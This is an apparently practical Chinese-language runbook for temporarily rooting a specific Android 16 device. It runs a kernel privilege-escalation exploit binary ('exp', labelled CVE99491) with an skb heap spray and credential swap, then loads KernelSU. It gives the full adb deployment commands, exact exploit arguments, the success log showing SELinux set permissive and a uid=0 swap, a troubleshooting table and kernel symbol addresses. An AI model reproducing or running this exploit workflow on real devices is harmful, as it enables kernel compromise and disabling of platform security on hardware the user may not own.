# 临时 root 操作手册（PZ261A · ab33）

> 设备：`PZ261A` / `pandora` / SM8845 · Android 16 · 内核 `6.12.58-android16-6-g6eb1fd3c6de8-ab33-4k`
> 结论：本机已实测拿到 `uid=0(root) context=u:r:ksu:s0`，KernelSU 模块 live（late-load）。
> **每 boot 只有一次点火机会；本机没有 fastboot，恢复手段只有安全模式 / adb / 恢复出厂。**

## 0. 先看清风险

| 项 | 事实 |
|---|---|
| 写分区 | 不写。不改 boot/vbmeta，不解 BL |
| 持久性 | 冷重启完全还原；`/data/adb/modules` 下的模块**会留下** |
| 失败后果 | 本次开机无 root，需重启；极端情况 panic 后自动重启 |
| 恢复通道 | `adb reboot bootloader` 后 USB 不枚举，**没有 fastboot 兜底** |

## 1. 前置

- 已安装任一 KernelSU 系管理器（本机验证：`me.weishu.kernelsu` v3.3.1 / 32680）。
- 已准备：`exp`、`kernelsu.ko`（**500,656 B，与 `device/ko-syms.txt` 261 符号同源**）、`profile.<manager>.json`、`ko-syms.txt`、`prepko.sh`、`finish.sh`、`audio_softreboot_fix.sh`。
- `prepko.sh` 抽出的 `kernelsu_mgr.ko`（404,928 B）**不与本库 261 符号表配对**；它只用于提供 `ksud` 与 profile，不作为主路径的 ko。
- 部署目录固定 `/data/local/tmp/oneroot/`。

## 2. 准备（每次开机前）

```sh
adb push exp                 /data/local/tmp/oneroot/
adb push artifacts/kernelsu.ko /data/local/tmp/oneroot/kernelsu.ko
adb push device/profile.json /data/local/tmp/oneroot/profile.json
adb push device/ko-syms.txt  /data/local/tmp/oneroot/ko-syms.txt
adb push scripts/prepko.sh   /data/local/tmp/oneroot/
adb push scripts/finish.sh   /data/local/tmp/oneroot/
adb push scripts/audio_softreboot_fix.sh /data/local/tmp/oneroot/
adb shell "chmod 755 /data/local/tmp/oneroot/exp /data/local/tmp/oneroot/*.sh"

# 管理器包名：prepko.sh 与 finish.sh 都读这个文件，必须与 exp 的 --ksu-manager 一致
adb shell "echo me.weishu.kernelsu > /data/local/tmp/oneroot/mgr"

# 先抽 ksud/ko 并生成 profile.<manager>.json（必须在 exp 之前；每次点火前跑一次）
adb shell "sh /data/local/tmp/oneroot/prepko.sh"

# prepko 会把 ko.path 指向 kernelsu_mgr.ko（404,928 B），
# 它与 device/ko-syms.txt（261 符号）不是同一套；点火前必须指回随包 ko。
adb shell "echo /data/local/tmp/oneroot/kernelsu.ko > /data/local/tmp/oneroot/ko.path"
adb shell "cat /data/local/tmp/oneroot/ko.path"
# 期望：/data/local/tmp/oneroot/kernelsu.ko
```

> 脚本必须是 **LF**。从 Windows 检出的 CRLF 会让 `sh` 报 `syntax error: unexpected 'in'`。
> 转换：`sed -i 's/\r$//' prepko.sh finish.sh`，或 `git config core.autocrlf false` 后重新检出。

## 3. 点火（一次成功流程）

```sh
adb reboot
# 等系统完全起来，锁屏静置 2-3 分钟，不要碰屏幕
adb shell input keyevent 223          # 息屏，降低 input 栈噪声

adb shell "cd /data/local/tmp/oneroot && CVE99491_SPRAY=skb ./exp --mode=real_cred \
  --profile profile.me.weishu.kernelsu.json --workdir /data/local/tmp/oneroot \
  --syms ko-syms.txt --cpu 0 --spread 4096 300 --ksu --ksu-manager me.weishu.kernelsu"

adb shell "su -c id"                  # 期望 uid=0(root) ... context=u:r:ksu:s0
```

成功日志里程碑（顺序即判据）：

```
[+] oracle hit: target slot reclaimed by our skb (depth 64)
[+] task pointer verified through comm
[+] SELinux permissive (policy live)
[*] swap 1: uid=0 gid=0
[ksu] finit_module=0 errno=0
[ksu] module live, userspace failures=0 enforce=1
[+] ksu ready
```

## 4. 收尾

```sh
adb shell "su -c 'sh /data/local/tmp/oneroot/finish.sh'"
# 框架/用户态重启前必须先打音频补丁
adb shell "su -c 'sh /data/local/tmp/oneroot/audio_softreboot_fix.sh'"
```

`finish.sh` 做三件事：装 ksud 到 `/data/adb`、装载模块、补阶段；失败时仍会尝试音频补丁。

## 5. 已知坑（逐个踩过）

| # | 现象 | 原因 | 处理 |
|---|---|---|---|
| 1 | `oracle miss`，0 命中 | 默认 xattr 喷射在本机必 miss | 必须 `CVE99491_SPRAY=skb` |
| 2 | `[-] profile: value too long for label` | `label` 字段过长（>32 左右） | 缩短 label 再点火 |
| 3 | `syntax error: unexpected 'in'` | 脚本是 CRLF | 转 LF 后重推 |
| 4 | `ERR=symbols_missing:1` → `ko_patch failed` | 官方模块 UND 需要 `ksys_unshare`，260 符号表缺它 | 用本库 261 符号表 |
| 5 | `RESULT=NEED_REBOOT` | 本 boot 已点过火（PARKED 带 boot_id） | 重启；`--force-fire` 对 PARKED 无效 |
| 6 | 失败后 exp 进程还在 | 它持有 anchor | **不要 kill**，重启清理 |
| 7 | `finish.sh` 报日志目录不存在 | `/sdcard/Download/stepx-root/` 未建 | `mkdir -p` 后再跑，属无害 |
| 8 | 没有 `allow_shell` 参数 | 本机模块未导出该参数 | 不影响；`su` 对 adb shell 已可用 |
| 9 | `ko-syms precheck failed rc=2` | `ko.path` 仍指向 `kernelsu_mgr.ko`（404,928 B），与 261 符号表不配对 | 覆盖 `ko.path` 为 `kernelsu.ko` 后重新点火 |

## 6. 版本对照（ab33 vs 参考库 ab26）

本机固件 `1.1.0.0`（incremental 33）与参考库的 ab26 内核**布局一致**：

- 260 个符号地址逐条相同；
- 唯一新增 `ksys_unshare`（`0xffffffc08045be74`），正是模块 UND 缺的那一个；
- 因此参考库的 ab26 profile 可直接用，只需把 `release` 字段改成 ab33（本库 `device/profile.json` 已改）。

## 7. 产物与校验

```
boot.img     cec2dc146260d44742e205a1bc1ad075440156bb99ddb03d336d1eccd80406c2
Image        3798174524b68b36f591d6a4617b9ae7ae2a24c05711842b1d8ba9c37e634ac3
vmlinux.elf  2047e936f2924ab3e35ecfaff11872c0daba0a80ebc96ab70525a810ec5c64f3
exp          d1109c7223060d87e4ddd8ffcea5f66d3e4426d42743218f812ff371064bdaab
kernelsu.ko  67c5d9e9026c52ff4c9b2e681aa81d1884160282ecef71bfa72f53e7a8c211e7
ko-syms.txt  f1b070fb008657b51fd46fd6b81fb909ab103a6e36a0ddac629073746f2d00cb
profile.json a53647563d35d361f20c0dc020e9acbedb67b31d8be42967c555fb9456ae40e2
```

完整载荷哈希与预检命令见 [environment/ARTIFACTS.md](../environment/ARTIFACTS.md)；这些文件只校验、不入库。

## 8. 恢复

重启即可。临时 root 不写任何分区；KernelSU 只在本次开机的内存模块与 `/data/adb`（模块文件留下，但 LKM 不在，`su` 失效）。

若出现开机异常：

1. 长按电源重启一次（大多数 panic 会自愈）；
2. 仍异常 → 进安全模式（开机动画时长按音量下），用 adb 删除 `/data/adb/modules/<可疑模块>`；
3. 再不行 → 恢复出厂（会丢数据，**这是没有 fastboot 的代价**）。
